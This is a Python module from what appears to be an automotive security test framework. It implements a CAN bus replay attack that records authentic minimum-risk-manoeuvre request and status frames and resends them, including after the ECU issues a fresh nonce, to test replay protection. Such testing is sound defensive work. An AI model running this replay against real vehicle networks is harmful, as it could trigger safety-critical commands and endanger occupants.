"""replay: record authentic 0x0F0 requests and 0x1A0 status frames, resend them later and again
after the ECU has issued a fresh nonce. Needs no key."""

from __future__ import annotations

import can

from cabinguard.attacks.core import (
    Attacker,
    AttackOptions,
    AttackResult,
    Frame,
    decode_acks,
    judge,
    oracle_state,
)
from cabinguard.protocol.ids import AckStatus, CanId
from cabinguard.protocol.secure_frame import FRAME_LEN


def _authentic(frames: list[Frame], can_id: int) -> list[Frame]:
    return [f for f in frames if f.can_id == can_id and len(f.data) == FRAME_LEN
            and not f.extended and not f.remote]


def _resend(att: Attacker, frames: list[Frame]) -> None:
    for fr in frames:
        att.send(fr.can_id, fr.data)


def replay(bus: can.BusABC, opts: AttackOptions) -> AttackResult:
    att = Attacker(bus, opts)
    att.drain()
    if opts.scenario:
        opts.scenario(True)  # lab hook: an honest DMS runs one full event while we listen
    else:
        opts.sleep(opts.record_s)  # live run: an event must happen during this window
    seen = att.drain()
    requests = _authentic(seen, CanId.MRM_REQUEST)
    statuses = _authentic(seen, CanId.DMS_STATUS)
    recorded = {"0x0F0": len(requests), "0x1A0": len(statuses)}
    old_nonces = {a["nonce"] for a in decode_acks(seen) if a["status"] == AckStatus.NONCE_ISSUED.name}
    evidence = [f"recorded {len(requests)} request(s) and {len(statuses)} status frame(s)"]
    base = oracle_state(opts)
    acks: list[dict] = []

    opts.sleep(opts.later_s)  # replay later, no new event
    att.drain()
    _resend(att, requests + statuses)
    acks += decode_acks(att.wait(opts.settle_s))
    evidence.append(f"replayed everything after {opts.later_s}s: {len(acks)} ack(s)")

    if opts.scenario:
        opts.scenario(False)  # lab hook: a new event reaches VERIFICATION, a fresh nonce is issued
    else:
        opts.sleep(opts.later_s)
    fresh = [a for a in decode_acks(att.drain()) if a["status"] == AckStatus.NONCE_ISSUED.name]
    new_nonce = [a["nonce"] for a in fresh if a["nonce"] not in old_nonces]
    evidence.append(f"fresh nonce observed: {bool(new_nonce)}")
    att.drain()
    _resend(att, requests + statuses)
    acks += decode_acks(att.wait(opts.settle_s))
    return judge("replay", att, acks, base=base, evidence=evidence,
                 extra_observed={"recorded": recorded, "fresh_nonce_seen": bool(new_nonce)})
